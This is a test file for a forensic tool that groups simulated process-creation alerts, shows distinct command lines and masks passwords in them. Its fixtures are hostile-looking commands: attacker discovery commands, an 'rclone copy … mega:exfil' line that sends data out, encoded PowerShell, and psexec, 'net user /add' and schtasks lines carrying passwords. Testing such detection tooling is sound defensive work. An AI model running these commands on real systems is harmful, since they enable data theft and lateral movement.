import { describe, it, expect } from "vitest";
import {
  groupMemberLines,
  renderGroupMembers,
  DEFAULT_MAX_MEMBER_LINES,
  MEMBER_LINE_CAP,
} from "../../src/analysis/synthGroupMembers.js";
import { FORMS, leak, masked, PASSWORD, words } from "./cutMaskingFixtures.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

const IMAGE = "C:\\Users\\Public\\Sim\\hosts\\CONFLUENCE01\\Confluence\\tomcat9.exe";

function proc(id: string, second: number, args: string, extra: Partial<ForensicEvent> = {}): ForensicEvent {
  return {
    id,
    timestamp: `2026-09-21T15:00:${String(second).padStart(2, "0")}.000Z`,
    description: `Chainsaw/Sigma: Potential Defense Evasion Via Binary Rename - Sysmon Process create (EID 1) - Image=${IMAGE} - CommandLine=… ${args}`,
    severity: "Medium",
    mitreTechniques: [],
    relatedFindingIds: [],
    sourceScreenshots: [],
    asset: "DESKTOP-16OJFO6.localdomain",
    path: IMAGE,
    processName: "tomcat9.exe",
    parentName: "powershell.exe",
    commandLine: `"${IMAGE}" ${args}`,
    ...extra,
  };
}

// The scenario-017 burst: six process creations of one renamed binary (same hash → one group), each a
// different discovery command. The representative row shows only `whoami`; the members carry the rest.
const BURST = [
  proc("14e79", 50, "/d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c whoami"),
  proc("14e80", 51, "/d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c query user"),
  proc("14e81", 52, "/d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c tasklist"),
  proc("14e82", 53, "/d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c taskkill /f /im powershell.exe"),
  proc("14e83", 54, "/d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c hostname"),
  proc("14e84", 55, "/d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c ipconfig"),
];

describe("groupMemberLines", () => {
  it("names every member whose command differs from the representative, with id, time and host", () => {
    const { lines, distinct, more } = groupMemberLines(BURST);
    expect(distinct).toBe(6);
    expect(more).toBe(0);
    expect(lines).toHaveLength(5); // the representative's own command is already on its row
    expect(lines[0]).toBe(
      "[14e80 15:00:51 DESKTOP-16OJFO6.localdomain] … /d /v:off /c echo CANARY tomcat9.exe -^> cmd.exe /c query user",
    );
    expect(lines.map((l) => l.slice(1, 6))).toEqual(["14e80", "14e81", "14e82", "14e83", "14e84"]);
    expect(lines[2]).toContain("/c taskkill /f /im powershell.exe");
  });

  it("returns nothing for an identical burst — the row renders exactly as before", () => {
    const same = [0, 1, 2, 3].map((i) => proc(`s${i}`, i, "/c whoami"));
    expect(groupMemberLines(same)).toEqual({ lines: [], distinct: 1, more: 0, hiddenIds: [] });
  });

  it("dedups on the arguments — image quoting and whitespace runs do not split a command", () => {
    const events = [
      proc("a", 1, "/c whoami"),
      proc("b", 2, "/c   whoami"),
      proc("c", 3, "/c whoami", { commandLine: `${IMAGE} /c whoami` }), // bare image, no quotes
      proc("d", 4, "/c hostname"),
    ];
    const { lines, distinct } = groupMemberLines(events);
    expect(distinct).toBe(2);
    expect(lines).toHaveLength(1);
    expect(lines[0]).toContain("[d ");
  });

  it("keeps case-distinct payloads apart — two encoded commands are two commands", () => {
    const events = [
      proc("a", 1, "/c powershell -enc SQBFAFgA"),
      proc("b", 2, "/c powershell -enc sqbfafga"),
      proc("c", 3, "/c powershell -enc SQBFAFgA"),
    ];
    const { lines, distinct } = groupMemberLines(events);
    expect(distinct).toBe(2);
    expect(lines).toEqual(["[b 15:00:02 DESKTOP-16OJFO6.localdomain] … /c powershell -enc sqbfafga"]);
  });

  it("keeps the whole asset — IP-addressed hosts must not collapse to their first octet", () => {
    const { lines } = groupMemberLines([
      proc("a", 1, "/c whoami", { asset: "10.1.1.5" }),
      proc("b", 2, "/c hostname", { asset: "10.2.2.6" }),
      proc("c", 3, "/c ipconfig", { asset: "fe80::1" }),
    ]);
    expect(lines[0]).toBe("[b 15:00:02 10.2.2.6] … /c hostname");
    expect(lines[1]).toBe("[c 15:00:03 fe80::1] … /c ipconfig");
  });

  it("falls back to the command line scraped from the description when the structured field is absent", () => {
    const events = [
      proc("a", 1, "/c whoami", { commandLine: undefined }),
      proc("b", 2, "/c hostname", { commandLine: undefined }),
    ];
    const { lines } = groupMemberLines(events);
    expect(lines).toHaveLength(1);
    expect(lines[0]).toContain("/c hostname");
  });

  it("skips members with no command line at all, and yields nothing when none has one", () => {
    const bare = [0, 1, 2].map((i) =>
      proc(`n${i}`, i, "", { commandLine: undefined, description: "Sigma: something fired" }),
    );
    expect(groupMemberLines(bare)).toEqual({ lines: [], distinct: 0, more: 0, hiddenIds: [] });
  });

  it("caps the list and reports the remainder", () => {
    const many = Array.from({ length: 20 }, (_, i) => proc(`m${i}`, i, `/c cmd${i}`));
    const { lines, distinct, more } = groupMemberLines(many);
    expect(distinct).toBe(20);
    expect(lines).toHaveLength(DEFAULT_MAX_MEMBER_LINES);
    expect(more).toBe(20 - 1 - DEFAULT_MAX_MEMBER_LINES);
    expect(groupMemberLines(many, 3).lines).toHaveLength(3);
  });

  it("returns the id of each hidden distinct line, one per counted command (#2681)", () => {
    const many = Array.from({ length: 20 }, (_, i) => proc(`m${i}`, i, `/c cmd${i}`));
    // a repeat of a hidden command adds no id; a repeat of a shown one adds none either
    const withRepeats = [...many, proc("r1", 40, "/c cmd19"), proc("r2", 41, "/c cmd1")];
    const { more, hiddenIds } = groupMemberLines(withRepeats);
    expect(hiddenIds).toHaveLength(more);
    expect(hiddenIds).toEqual(["m13", "m14", "m15", "m16", "m17", "m18", "m19"]);
  });

  it("hides nothing when every member repeats one command (#2681)", () => {
    const same = Array.from({ length: 30 }, (_, i) => proc(`s${i}`, i, "/c whoami"));
    expect(groupMemberLines(same).hiddenIds).toEqual([]);
  });

  it("keeps the tail of a long command line — the target sits at the end", () => {
    const long = `/c powershell -nop -w hidden -c "${"A".repeat(MEMBER_LINE_CAP)}" ; rclone copy X:\\ mega:exfil`;
    const { lines } = groupMemberLines([proc("a", 1, "/c whoami"), proc("b", 2, long)]);
    expect(lines[0].length).toBeLessThanOrEqual(
      MEMBER_LINE_CAP + "[b 15:00:02 DESKTOP-16OJFO6.localdomain] ".length,
    );
    expect(lines[0]).toContain("mega:exfil");
    expect(lines[0]).toContain(" … ");
  });

  it("omits the host when the member carries none and the seconds when the timestamp is unparseable", () => {
    const { lines } = groupMemberLines([
      proc("a", 1, "/c whoami"),
      proc("b", 2, "/c hostname", { asset: undefined, timestamp: "unknown" }),
    ]);
    expect(lines[0]).toBe("[b] … /c hostname");
  });
});

describe("renderGroupMembers", () => {
  it("renders nothing for no lines", () => {
    expect(renderGroupMembers({ lines: [], distinct: 1, more: 0 })).toBe("");
  });

  it("joins the lines with the distinct count and the remainder", () => {
    const s = renderGroupMembers({
      lines: ["[b 15:00:02 h] … /c hostname", "[c 15:00:03 h] … /c ipconfig"],
      distinct: 9,
      more: 6,
    });
    expect(s).toBe(
      "; 9 distinct command lines — [b 15:00:02 h] … /c hostname; [c 15:00:03 h] … /c ipconfig; +6 more",
    );
  });
});

describe("a burst line that drops the program name (#4256)", () => {
  const burst = (image: string, args: (n: number) => string): ForensicEvent[] =>
    [0, 1, 2].map((n) => proc(`p${n}`, n, "", { path: image, commandLine: `${image} ${args(n)}` }));

  it.each([
    ["curl", "C:\\t\\curl.exe", (n: number) => `-u svc${n}:${PASSWORD} http://srv0${n}/`],
    ["mysql", "C:\\t\\mysql.exe", (n: number) => `-uroot -p${PASSWORD} shop${n}`],
    ["sqlplus", "/opt/ora/sqlplus", (n: number) => `svc${n}/${PASSWORD}@db1`],
    ["net user", "C:\\Windows\\net.exe", (n: number) => `user svc${n} ${PASSWORD} /add`],
    // #4265
    ["net use", "C:\\Windows\\net.exe", (n: number) => `use \\\\srv0${n}\\c$ ${PASSWORD} /user:svc`],
    ["psexec", "C:\\t\\PsExec.exe", (n: number) => `\\\\srv0${n} -u svc -p ${PASSWORD} cmd`],
    ["schtasks", "C:\\Windows\\schtasks.exe", (n: number) => `/create /tn t${n} /ru svc /rp ${PASSWORD}`],
    ["plink", "C:\\t\\plink.exe", (n: number) => `-l svc -pw ${PASSWORD} srv0${n}`],
    ["rar", "C:\\t\\rar.exe", (n: number) => `a -hp${PASSWORD} out${n}.rar c:\\data`],
  ])("%s: no password, and every command still has its line", (_name, image, args) => {
    const { lines, distinct } = groupMemberLines(burst(image, args));
    expect(distinct).toBe(3);
    expect(lines).toHaveLength(2);
    expect(masked(lines.join("; "))).not.toContain(PASSWORD);
  });

  it("commands that differ only in the password are still counted apart", () => {
    const events = burst("C:\\t\\curl.exe", (n) => `-u svc:${PASSWORD}${n} http://srv01/`);
    expect(groupMemberLines(events).distinct).toBe(3);
  });

  it("a line without such a password is not changed", () => {
    const { lines } = groupMemberLines(burst("C:\\t\\curl.exe", (n) => `-s http://srv0${n}/ --token=a${n}`));
    expect(lines[0]).toMatch(/\] … -s http:\/\/srv01\/ --token=a1$/);
  });
});

describe("the cut of a long burst line (#4265)", () => {
  const TAG = "[p1 15:00:01 srv01] ";
  const burst = (args: string): ForensicEvent[] =>
    ["/c whoami", args, `${args} again`].map((a, n) => proc(`p${n}`, n, a, { asset: "srv01" }));

  // The value slides over each edge: the end of the kept start, and the start of the kept end.
  const EDGES: readonly (readonly [string, (text: string, step: number) => string])[] = [
    ["end of the start", (text, step) => `/c ${words(170 + step)} ${text} ${words(400)}`],
    ["start of the end", (text, step) => `/c ${words(500)} ${text} ${words(step)}`],
  ];

  describe.each(EDGES)("%s", (_edge, line) => {
    it.each(FORMS)("%s: no part of the value is left", (_name, text, value) => {
      for (let step = 0; step <= 140; step++) {
        const { lines, distinct } = groupMemberLines(burst(line(text, step)));
        expect(distinct).toBe(3);
        for (const shown of lines) {
          expect(shown.length).toBeLessThanOrEqual(TAG.length + MEMBER_LINE_CAP);
          expect(leak(masked(shown), value, value === PASSWORD ? 4 : 9), `step ${step}`).toBe("");
        }
      }
    });
  });

  it("a long line with no such value keeps the plain cut", () => {
    const args = `/c ${words(500).trim()} http://srv02/a`;
    const [shown] = groupMemberLines(burst(args)).lines;
    const line = `… ${args}`;
    expect(shown).toBe(`${TAG}${line.slice(0, 301).trimEnd()} … ${line.slice(-96).trimStart()}`);
  });
});
